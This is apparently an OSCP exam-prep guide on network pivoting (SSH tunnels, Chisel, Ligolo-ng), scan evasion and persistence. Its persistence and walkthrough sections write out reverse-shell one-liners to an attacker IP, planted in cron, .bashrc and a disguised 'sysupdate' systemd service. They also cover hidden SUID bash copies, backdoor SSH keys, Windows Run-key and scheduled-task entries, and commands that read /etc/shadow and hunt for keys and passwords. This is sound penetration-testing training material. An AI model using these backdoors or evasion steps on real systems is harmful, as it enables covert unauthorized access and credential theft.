# TUN1 — Tunneling, Pivoting & Persistence
### OSCP Exam Preparation Guide

---

## STEP 1: TUNNELING MINDSET

### 1.1 — Why Tunneling Matters in OSCP

- Real networks have **segmented subnets** — machines are not directly reachable
- Firewalls block direct connections — tunneling creates an indirect path
- OSCP labs have multiple network segments — you must pivot through compromised machines
- Covert channels help avoid detection during lateral movement

---

### 1.2 — Tunneling Types Overview

```
[Tunneling Types]
         |
    _____|__________
   |        |       |
  SSH    Chisel   Ligolo-ng
 Tunnel  (TCP)   (Layer 3)
   |
   |---- Local Forward (-L)   → access internal services
   |---- Remote Forward (-R)  → forward ports back to you
   |---- Dynamic (-D)         → SOCKS proxy via proxychains
```

**When to use which:**

| Tool | Best For | Requires |
|------|---------|---------|
| SSH `-L` | Single port forward to internal service | SSH access on jump host |
| SSH `-D` + proxychains | Route multiple tools through jump host | SSH access |
| Chisel | No SSH available, HTTP-based tunnel | Binary on both sides |
| Ligolo-ng | Full Layer 3 access, no proxychains needed | Binary on both sides |

---

### 1.3 — Understanding the Network Scenario

```
[Kali Attacker]
  10.10.10.5
       |
       | (exploit → shell)
       v
[DMZ / Jump Host — Compromised]
  10.10.10.10
  192.168.2.x  ← also has internal NIC
       |
       | (cannot reach directly from Kali)
       v
[Internal Target]
  192.168.2.20
  Port 80, 22, 445 etc.
```

**Goal:** Use the compromised DMZ machine as a bridge to reach internal targets.

---

## STEP 2: SSH TUNNELING

### 2.1 — SSH Local Port Forward (-L)

Local port forwarding maps a port on your Kali machine to a port on an internal machine, via the jump host.

**Syntax:**
```bash
ssh -L [local_port]:[internal_target_ip]:[target_port] user@jump_host
```

**Example — Access internal web server:**
```bash
ssh -L 8080:192.168.2.10:80 user@192.168.1.5
# Now open browser on Kali: http://127.0.0.1:8080
# Traffic flows: Kali:8080 → Jump Host → 192.168.2.10:80
```

**Visualization:**
```
[Kali:8080] ←──────────────────────→ [Jump Host] ←→ [Internal:80]
  localhost   SSH Encrypted Tunnel                     Target
```

**More examples:**
```bash
# Forward internal SSH to local port 2222
ssh -L 2222:192.168.2.20:22 user@10.10.10.10

# Forward internal RDP (Windows) to local port 3390
ssh -L 3390:192.168.2.30:3389 user@10.10.10.10

# Forward internal SMB
ssh -L 4450:192.168.2.20:445 user@10.10.10.10

# Connect to forwarded services:
ssh -p 2222 localhost           # internal SSH
xfreerdp /v:localhost:3390      # internal RDP
```

---

### 2.2 — SSH Remote Port Forward (-R)

Remote forwarding opens a port on the remote machine that tunnels back to your local machine. Used to receive reverse shells through a jump host.

**Syntax:**
```bash
ssh -R [remote_port]:[local_ip]:[local_port] user@jump_host
```

**Example — Catch reverse shell via jump host:**
```bash
ssh -R 4444:127.0.0.1:4444 user@compromised_machine
# Now: anything connecting to compromised_machine:4444
# gets forwarded to Kali:4444
```

**Visualization:**
```
[Internal machine]
  reverse shell → compromised:4444
                        |
                  SSH -R tunnel
                        |
                   [Kali:4444]
                   nc -lvnp 4444
```

---

### 2.3 — SSH Dynamic Forward (-D) — SOCKS Proxy

Dynamic forwarding creates a SOCKS5 proxy on your local machine. Route any tool through it to reach internal networks.

**Step 1 — Create the SOCKS proxy:**
```bash
ssh -D 9050 user@jump_host
# SOCKS5 proxy now listening on 127.0.0.1:9050
```

**Step 2 — Configure proxychains:**
```bash
sudo nano /etc/proxychains4.conf

# At the very end of the file, add:
socks5 127.0.0.1 9050

# Also set dynamic_chain at top (uncomment it)
dynamic_chain
```

**Step 3 — Route tools through the tunnel:**
```bash
# Nmap through tunnel (use -sT — SYN scan won't work through SOCKS)
proxychains nmap -sT -p 22,80,443,445 192.168.2.20

# Curl through tunnel
proxychains curl http://192.168.2.20

# Evil-WinRM through tunnel
proxychains evil-winrm -i 192.168.2.20 -u admin -p password

# CrackMapExec through tunnel
proxychains crackmapexec smb 192.168.2.0/24

# Firefox through tunnel
proxychains firefox
```

---

### 2.4 — SSH Tunneling Decision Tree

```
[Need to reach internal target]
              |
              v
   [Have SSH access on jump host?]
      YES /             \ NO
         /               \
[SSH options]       [Use Chisel or
         |           Ligolo-ng]
         v
[How many ports need forwarding?]
   ONE /              \ MANY/ALL
      /                \
[SSH -L              [SSH -D +
 single port]         Proxychains
                       SOCKS proxy]
         |
         v
[Need to receive reverse shell?]
   YES → SSH -R
```

---

### 2.5 — SSH Useful Flags

| Flag | Meaning | Example |
|------|---------|---------|
| `-N` | No command, just tunnel (no shell) | `ssh -N -D 9050 user@host` |
| `-f` | Fork to background automatically | `ssh -f -N -D 9050 user@host` |
| `-v` | Verbose (debug connection) | `ssh -v -L 8080:...` |
| `-p` | Custom SSH port | `ssh -p 2222 user@host` |
| `-i` | Private key file | `ssh -i id_rsa user@host` |

**Complete background tunnel (set and forget):**
```bash
ssh -N -f -D 9050 user@jump_host -p 22
# Runs in background, creates SOCKS proxy
# Verify it's running:
ps aux | grep ssh
```

---

## STEP 3: CHISEL — TCP TUNNELING OVER HTTP

### 3.1 — What is Chisel?

- Written in Go — single binary, no dependencies
- Creates TCP tunnels wrapped inside HTTP/HTTPS
- Works when SSH is not available on the target
- Client runs on compromised machine, server runs on Kali

---

### 3.2 — Download and Setup

**On Kali:**
```bash
# Download from GitHub releases
wget https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_linux_amd64.gz
gunzip chisel_1.9.1_linux_amd64.gz
mv chisel_1.9.1_linux_amd64 chisel
chmod +x chisel

# Verify it works
./chisel --version
```

**Transfer to compromised target:**
```bash
# On Kali — host it
python3 -m http.server 80

# On compromised machine — download it
wget http://KALI_IP/chisel -O /tmp/chisel
chmod +x /tmp/chisel
```

**For Windows targets:**
```bash
# Download Windows binary on Kali
wget https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_windows_amd64.gz
gunzip chisel_1.9.1_windows_amd64.gz
mv chisel_1.9.1_windows_amd64 chisel.exe
# Transfer to Windows target via smb/http
```

---

### 3.3 — Chisel Server (Run on Kali)

```bash
# Start server — accept reverse connections from clients
./chisel server -p 8000 --reverse

# With verbose output (for debugging)
./chisel server -p 8000 --reverse -v

# Flags:
# -p 8000    → listen on port 8000
# --reverse  → allow clients to create reverse tunnels
```

---

### 3.4 — Chisel Client — SOCKS Proxy (Run on Compromised Machine)

```bash
# Create reverse SOCKS5 proxy — route all internal traffic
./chisel client KALI_IP:8000 R:9050:socks

# R:        → reverse connection (client to server)
# 9050      → SOCKS proxy port on Kali
# socks     → SOCKS5 proxy mode
```

Now configure proxychains on Kali (same as SSH -D):
```bash
echo "socks5 127.0.0.1 9050" >> /etc/proxychains4.conf
proxychains nmap -sT 192.168.2.20
```

---

### 3.5 — Chisel Client — Single Port Forward

```bash
# Forward a specific internal port to Kali localhost
# Server (Kali):
./chisel server -p 8000 --reverse

# Client (compromised machine):
./chisel client KALI_IP:8000 R:8080:192.168.2.10:80
# Now on Kali: http://localhost:8080 → internal 192.168.2.10:80

# Multiple ports:
./chisel client KALI_IP:8000 R:8080:192.168.2.10:80 R:2222:192.168.2.10:22
```

---

### 3.6 — Chisel over HTTPS (Evade Detection)

```bash
# Server with TLS
./chisel server -p 443 --reverse --tls-key server.key --tls-cert server.crt

# Client connecting over HTTPS
./chisel client --tls-skip-verify https://KALI_IP:443 R:9050:socks
```

---

### 3.7 — Chisel Flow Diagram

```
[Kali]
  chisel server :8000 --reverse
  proxychains → socks5 9050
         |
         | (HTTP tunnel)
         |
[Compromised Machine]
  chisel client KALI:8000 R:9050:socks
         |
         | (direct access)
         v
[Internal Network]
  192.168.2.x
  accessed via proxychains on Kali
```

---

## STEP 4: LIGOLO-NG — MODERN LAYER 3 PIVOTING

### 4.1 — Why Ligolo-ng is Better

| Feature | Proxychains/SSH | Ligolo-ng |
|---------|----------------|-----------|
| Layer | Application (Layer 7) | Network (Layer 3) |
| Proxychains needed | Yes | No |
| Speed | Slow | Fast |
| UDP support | No | Yes |
| Ping/ICMP | No | Yes |
| Setup complexity | Simple | Moderate |
| Reliability | Moderate | High |
| OSCP 2024 | Still works | Recommended |

With Ligolo-ng, internal machines appear as if they are directly on your network. No proxychains needed — use any tool normally.

---

### 4.2 — Download Setup

**On Kali — download proxy (server component):**
```bash
wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.6.2/proxy_linux_amd64
mv proxy_linux_amd64 ligolo-proxy
chmod +x ligolo-proxy
```

**Download agent (runs on compromised machine):**
```bash
# Linux agent
wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.6.2/agent_linux_amd64
mv agent_linux_amd64 ligolo-agent
chmod +x ligolo-agent

# Windows agent (if target is Windows)
wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.6.2/agent_windows_amd64.exe
mv agent_windows_amd64.exe ligolo-agent.exe
```

---

### 4.3 — Step-by-Step Ligolo-ng Setup

**STEP 1 — Create tunnel interface on Kali (one time only):**
```bash
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up
# Verify:
ip link show ligolo
```

**STEP 2 — Start the proxy on Kali:**
```bash
./ligolo-proxy -selfcert -laddr 0.0.0.0:11601
# -selfcert  → generate self-signed TLS certificate
# -laddr     → listen address and port
# You will see: ligolo-ng proxy console
```

**STEP 3 — Start the agent on compromised machine:**
```bash
# Linux:
./ligolo-agent -connect KALI_IP:11601 -ignore-cert

# Windows:
ligolo-agent.exe -connect KALI_IP:11601 -ignore-cert

# -ignore-cert → skip TLS certificate verification (self-signed)
```

**STEP 4 — In the Ligolo proxy console on Kali:**
```bash
# List connected sessions
session
# Select your session (type the number)
1

# Start the tunnel
start
# You will see: Tunnel started
```

**STEP 5 — Add route to internal network on Kali:**
```bash
# Add route so Kali knows to send 192.168.2.x through ligolo
sudo ip route add 192.168.2.0/24 dev ligolo

# Verify:
ip route show | grep ligolo

# Now test:
ping 192.168.2.20          # should respond!
nmap -sV 192.168.2.20      # direct scan — no proxychains!
curl http://192.168.2.20   # direct access!
```

---

### 4.4 — Ligolo-ng Flow Diagram

```
[Kali]
  ligolo-proxy :11601 (listening)
  ip route → 192.168.2.0/24 via ligolo interface
         |
         | (TLS encrypted HTTPS tunnel)
         |
[Compromised Machine]
  ligolo-agent → connects OUT to Kali:11601
         |
         | (Layer 3 tunnel — like a VPN)
         v
[Internal Network 192.168.2.0/24]
  Kali can now reach everything directly!
  No proxychains, no -sT required, UDP works too
```

---

### 4.5 — Multiple Pivots (Double Pivot)

When you have two hops: Kali → DMZ → Internal → Deep Internal.

```bash
# Get shell on second internal machine (192.168.2.20)
# Transfer ligolo-agent to that machine
# Connect second agent from 192.168.2.20:
./ligolo-agent -connect KALI_IP:11601 -ignore-cert

# In Ligolo proxy console — select new session
session
2

start

# Add route to deeper network
sudo ip route add 192.168.3.0/24 dev ligolo

# Now reach 192.168.3.x directly!
```

```
[Kali] → [DMZ 10.10.10.10] → [Internal 192.168.2.20] → [Deep 192.168.3.x]
         Agent 1                Agent 2                   Directly reachable
```

---

### 4.6 — Listener for Reverse Shells through Ligolo

To catch a reverse shell from an internal machine back to Kali:

```bash
# In ligolo proxy console — add a listener on the agent machine
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444

# Now trigger reverse shell on internal machine targeting:
# compromised_machine_ip:4444
# It will be forwarded to Kali:4444

# Start your listener on Kali:
nc -lvnp 4444
```

---

## STEP 5: EVADING DETECTION

### 5.1 — How IDS/IPS Detects Tunneling

- Unusual traffic volume on unexpected ports
- Non-standard protocol signatures (e.g., SSH on port 80)
- High frequency of small identical packets (timing analysis)
- Known tool signatures in packet content
- Connections to unusual geographic locations

---

### 5.2 — Slow and Low Scanning

```bash
# Slow nmap scan — less noisy
nmap --scan-delay 1s --max-rate 10 TARGET_IP

# Timing templates (T0=slowest, T5=fastest):
nmap -T0 TARGET_IP    # paranoid — very slow, very quiet
nmap -T1 TARGET_IP    # sneaky
nmap -T2 TARGET_IP    # polite
nmap -T3 TARGET_IP    # normal (default)
nmap -T4 TARGET_IP    # aggressive — OSCP lab safe
nmap -T5 TARGET_IP    # insane — very noisy

# OSCP recommendation: -T3 or -T4
```

---

### 5.3 — Nmap Decoy Scans

```bash
# Use 10 random decoy IPs alongside your real scan
nmap -D RND:10 TARGET_IP

# Specify exact decoy IPs
nmap -D 10.0.0.1,10.0.0.2,10.0.0.3 TARGET_IP

# Spoof source port (appear as DNS traffic)
nmap --source-port 53 TARGET_IP
nmap -g 53 TARGET_IP
```

---

### 5.4 — Packet Fragmentation

```bash
# Fragment packets — bypass simple firewall rules
nmap -f TARGET_IP

# Custom MTU (must be multiple of 8)
nmap --mtu 8 TARGET_IP
nmap --mtu 16 TARGET_IP

# Send bad checksums (test IDS)
nmap --badsum TARGET_IP
```

---

### 5.5 — Encrypt Traffic

```bash
# SSH tunnels are already AES encrypted
# Chisel — use HTTPS mode (port 443 looks like HTTPS)
./chisel server -p 443 --reverse

# Ligolo-ng — TLS encrypted by default with -selfcert

# Use port 443 for callbacks — blends with HTTPS traffic
# Common low-alert ports: 80, 443, 8080, 8443, 53
```

---

### 5.6 — Evasion Decision Tree

```
[Need to scan/tunnel without alerting IDS]
               |
               v
    [What is the risk level?]
    LOW /                  \ HIGH
       /                    \
[-T4 is fine]          [-T1 or -T2
 Normal lab             scan-delay 2s]
                               |
                               v
                    [Tunneling traffic?]
                    YES /          \ NO
                       /            \
               [Use port 443      [Fragment
                HTTPS/TLS]         packets -f]
                       |
                  [Ligolo-ng or
                   Chisel HTTPS]
```

---

## STEP 6: PERSISTENCE — LINUX

### 6.1 — Why Persistence Matters

- Shells can die — network instability, process crash, timeout
- Machines can reboot — lose access
- OSCP: you need reliable access to collect flags
- Real pentests: maintain access for the engagement duration

---

### 6.2 — Persistence Decision Tree

```
[Shell obtained]
       |
       v
[Are you root?]
  YES /       \ NO
     /         \
[System-level  [User-level
 persistence]   persistence]
     |               |
 Cron job        User cron
 Systemd svc     .bashrc
 SUID binary     SSH keys
 /etc/rc.local
```

---

### 6.3 — Cron Job Persistence

```bash
# Edit root crontab (if you are root)
crontab -e

# Add reverse shell — runs every minute:
* * * * * bash -i >& /dev/tcp/KALI_IP/4444 0>&1

# Cron time format:
# * * * * * command
# | | | | |
# | | | | day of week (0-7)
# | | | month (1-12)
# | | day of month (1-31)
# | hour (0-23)
# minute (0-59)

# Every 5 minutes:
*/5 * * * * bash -i >& /dev/tcp/192.168.45.200/4444 0>&1

# System-wide cron (root only):
echo "* * * * * root bash -i >& /dev/tcp/192.168.45.200/4444 0>&1" \
  >> /etc/cron.d/sysupdate

# User-level cron:
crontab -e -u www-data
* * * * * /tmp/.update.sh
```

---

### 6.4 — .bashrc / .profile Backdoor

Runs when the user opens a new shell or logs in.

```bash
# Add to user's .bashrc — triggers on new terminal
echo "bash -i >& /dev/tcp/192.168.45.200/4444 0>&1" >> ~/.bashrc

# Or .profile — triggers on login
echo "bash -i >& /dev/tcp/192.168.45.200/4444 0>&1" >> ~/.profile

# More subtle — run in background, hide output:
echo "(bash -i >& /dev/tcp/192.168.45.200/4444 0>&1) &" >> ~/.bashrc

# Root profile:
echo "bash -i >& /dev/tcp/192.168.45.200/4444 0>&1" >> /root/.bashrc
```

---

### 6.5 — SSH Key Persistence (Most Reliable)

This gives you clean, stable SSH access — no reverse shell needed.

```bash
# STEP 1 — Generate key pair on Kali:
ssh-keygen -t rsa -b 4096 -f backdoor_key -N ""
# Creates: backdoor_key (private) and backdoor_key.pub (public)

# STEP 2 — Add public key to target's authorized_keys:
mkdir -p ~/.ssh
chmod 700 ~/.ssh
echo "$(cat backdoor_key.pub)" >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys

# Or as one command if you already have SSH access:
ssh-copy-id -i backdoor_key.pub user@TARGET_IP

# STEP 3 — Connect from Kali anytime:
ssh -i backdoor_key user@TARGET_IP

# For root persistence:
mkdir -p /root/.ssh
echo "PUBLIC_KEY_CONTENT" >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
chmod 700 /root/.ssh
```

---

### 6.6 — SUID Binary Persistence (After Root)

Create a SUID copy of bash — any user can escalate to root.

```bash
# Copy bash and set SUID bit
cp /bin/bash /tmp/.hidden_bash
chmod +s /tmp/.hidden_bash
# Or to a less obvious location:
cp /bin/bash /var/tmp/.sysupdate
chmod 4755 /var/tmp/.sysupdate

# Later — execute as any user to get root shell:
/tmp/.hidden_bash -p
# -p flag preserves elevated privileges
id
# uid=1001(user) gid=1001(user) euid=0(root)
```

---

### 6.7 — Systemd Service Persistence (Root — Linux)

Creates a persistent system service that survives reboots.

```bash
# Create the backdoor script
cat > /tmp/backdoor.sh << 'EOF'
#!/bin/bash
while true; do
  bash -i >& /dev/tcp/192.168.45.200/4444 0>&1
  sleep 60
done
EOF
chmod +x /tmp/backdoor.sh

# Create systemd service file
cat > /etc/systemd/system/sysupdate.service << 'EOF'
[Unit]
Description=System Update Service
After=network.target

[Service]
Type=simple
ExecStart=/tmp/backdoor.sh
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
EOF

# Enable and start
systemctl enable sysupdate.service
systemctl start sysupdate.service

# Verify:
systemctl status sysupdate.service
```

---

### 6.8 — Windows Persistence (Bonus)

**Registry Run Key:**
```cmd
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run \
  /v WindowsUpdate /t REG_SZ \
  /d "C:\Users\Public\shell.exe" /f

# HKLM (system-wide, requires admin):
reg add HKLM\Software\Microsoft\Windows\CurrentVersion\Run \
  /v WindowsUpdate /t REG_SZ \
  /d "C:\ProgramData\shell.exe" /f
```

**Scheduled Task:**
```cmd
# Trigger on user login
schtasks /create /tn "WindowsUpdate" \
  /tr "C:\Users\Public\shell.exe" \
  /sc onlogon /ru SYSTEM /f

# Trigger every minute
schtasks /create /tn "SysCheck" \
  /tr "C:\ProgramData\shell.exe" \
  /sc minute /mo 1 /f

# Verify:
schtasks /query /tn "WindowsUpdate"
```

**SSH Authorized Keys (Windows OpenSSH):**
```powershell
# For regular users
mkdir C:\Users\Administrator\.ssh
echo "PUBLIC_KEY" >> C:\Users\Administrator\.ssh\authorized_keys
```

---

## STEP 7: FULL ATTACK CHAIN SCENARIO

### 7.1 — Complete Two-Network Pivot Walkthrough

**Network Layout:**
```
Kali:           10.10.10.5
DMZ Machine:    10.10.10.10  (also has 192.168.2.x NIC)
Internal Target: 192.168.2.20
```

---

**STEP 1 — Initial shell on DMZ machine:**
```bash
# Use whatever exploit is applicable
# Confirm you have a shell
id
hostname
```

**STEP 2 — Discover internal network:**
```bash
# Check network interfaces
ip addr
ifconfig

# Check routing table
ip route
route

# ARP cache — recently contacted hosts
arp -a

# Hosts file
cat /etc/hosts

# Find other NICs
ip addr show | grep "inet "
```

**STEP 3 — Set up Ligolo-ng tunnel:**
```bash
# On Kali — create interface (if not done yet):
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up

# Start proxy on Kali:
./ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# Transfer agent to DMZ machine:
# (from your Kali HTTP server)
wget http://10.10.10.5/ligolo-agent -O /tmp/ligolo-agent
chmod +x /tmp/ligolo-agent

# Start agent on DMZ machine:
/tmp/ligolo-agent -connect 10.10.10.5:11601 -ignore-cert

# In Ligolo proxy console on Kali:
session
1
start

# Add route:
sudo ip route add 192.168.2.0/24 dev ligolo
```

**STEP 4 — Scan internal target directly:**
```bash
# No proxychains needed!
nmap -sV -sC 192.168.2.20
nmap -p- 192.168.2.20
```

**STEP 5 — Exploit internal target:**
```bash
# Normal exploitation — use whatever applies
# Web exploit, SMB exploit, etc.
# Reverse shell will need a listener:
# Add listener in Ligolo console:
listener_add --addr 0.0.0.0:5555 --to 127.0.0.1:5555

# On Kali:
nc -lvnp 5555

# Trigger reverse shell on 192.168.2.20 targeting 192.168.2.x(DMZ):5555
```

**STEP 6 — Persistence on both machines:**
```bash
# On DMZ machine (192.168.2.10):
ssh-keygen -t rsa -f /tmp/key
cat /tmp/key.pub >> ~/.ssh/authorized_keys

# Cron job backup:
echo "* * * * * /tmp/ligolo-agent -connect 10.10.10.5:11601 -ignore-cert &" \
  | crontab -

# On internal target (192.168.2.20):
echo "* * * * * bash -i >& /dev/tcp/192.168.2.10/5555 0>&1" | crontab -
```

**STEP 7 — Loot everything:**
```bash
# User credentials
cat /etc/passwd
cat /etc/shadow

# SSH keys
find / -name "id_rsa" 2>/dev/null
find / -name "*.pem" 2>/dev/null

# Config files with passwords
find / -name "*.conf" 2>/dev/null | xargs grep -i "password" 2>/dev/null
find / -name "*.php" 2>/dev/null | xargs grep -i "password" 2>/dev/null

# Flags
find / -name "*.txt" 2>/dev/null | xargs grep -li "flag" 2>/dev/null
find / -name "flag*" 2>/dev/null
find / -name "proof*" 2>/dev/null
find / -name "local.txt" 2>/dev/null
find / -name "proof.txt" 2>/dev/null
```

---

## TUN1 CHECKLIST

```
[ ] SSH -L (local forward) practiced — single port
[ ] SSH -D + proxychains configured and working
[ ] SSH -R (remote forward) understood
[ ] Chisel server started on Kali
[ ] Chisel client connected from target — SOCKS proxy working
[ ] Ligolo-ng interface created on Kali
[ ] Ligolo-ng proxy + agent full setup completed
[ ] Route added and internal host pinged directly
[ ] Cron job persistence added and tested
[ ] SSH key persistence set up — clean login working
[ ] .bashrc backdoor added
[ ] SUID binary created (after root)
[ ] Full 2-network pivot scenario completed end to end
```

---

## STUDENT SELF-TEST

> **Question:** You have a shell on compromised Linux machine at `10.10.10.10`. There is an internal machine at `192.168.2.20` with port 80 open. How do you access it using Ligolo-ng? Give exact steps and commands.

**Answer:**

```bash
# STEP 1 — On Kali: create tunnel interface (one time)
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up

# STEP 2 — On Kali: start Ligolo proxy
./ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# STEP 3 — Transfer agent to compromised machine
# On Kali (host the file):
python3 -m http.server 80

# On 10.10.10.10 (download):
wget http://KALI_IP/ligolo-agent -O /tmp/ligolo-agent
chmod +x /tmp/ligolo-agent

# STEP 4 — Run agent on compromised machine
/tmp/ligolo-agent -connect KALI_IP:11601 -ignore-cert

# STEP 5 — In Ligolo proxy console on Kali
session          # list sessions
1                # select session 1
start            # start the tunnel

# STEP 6 — Add route on Kali
sudo ip route add 192.168.2.0/24 dev ligolo

# STEP 7 — Access internal machine directly (no proxychains!)
curl http://192.168.2.20          # web access
nmap -sV 192.168.2.20            # scan
firefox http://192.168.2.20      # browser
```

---

## QUICK REFERENCE CARD

```
SSH TUNNELING
---------------------------------------------------------------------------
ssh -L 8080:192.168.2.10:80 user@JUMP    Local forward — access internal
ssh -D 9050 user@JUMP                     SOCKS proxy (use with proxychains)
ssh -R 4444:127.0.0.1:4444 user@TARGET   Remote forward — catch shells
ssh -N -f -D 9050 user@JUMP              Background SOCKS proxy

PROXYCHAINS
---------------------------------------------------------------------------
/etc/proxychains4.conf → add: socks5 127.0.0.1 9050
proxychains nmap -sT -p 80,443 192.168.2.x
proxychains evil-winrm -i 192.168.2.10 -u admin -p pass

CHISEL
---------------------------------------------------------------------------
./chisel server -p 8000 --reverse                  (Kali)
./chisel client KALI:8000 R:9050:socks             (target — SOCKS)
./chisel client KALI:8000 R:8080:192.168.2.10:80  (target — port fwd)

LIGOLO-NG
---------------------------------------------------------------------------
sudo ip tuntap add user kali mode tun ligolo       Create interface
sudo ip link set ligolo up                         Bring it up
./ligolo-proxy -selfcert -laddr 0.0.0.0:11601     Start proxy (Kali)
./ligolo-agent -connect KALI:11601 -ignore-cert    Start agent (target)
[proxy console] session → 1 → start               Connect session
sudo ip route add 192.168.2.0/24 dev ligolo       Add route

PERSISTENCE — LINUX
---------------------------------------------------------------------------
crontab -e → * * * * * bash -i >& /dev/tcp/IP/4444 0>&1   Cron shell
echo "bash -i >& /dev/tcp/IP/4444 0>&1" >> ~/.bashrc       Bashrc
ssh-keygen -f key → echo pub >> ~/.ssh/authorized_keys     SSH key
cp /bin/bash /tmp/.x; chmod +s /tmp/.x                     SUID bash
/tmp/.x -p                                                  Use SUID

EVASION
---------------------------------------------------------------------------
nmap -T2 --scan-delay 1s TARGET     Slow scan
nmap -D RND:10 TARGET               Decoy scan
nmap -f TARGET                      Fragment packets
nmap --source-port 53 TARGET        Spoof source port
```

---

*TUN1 COMPLETE*

**Next:** Use TUN2 — DNS Tunneling + Advanced Evasion + Double Pivot
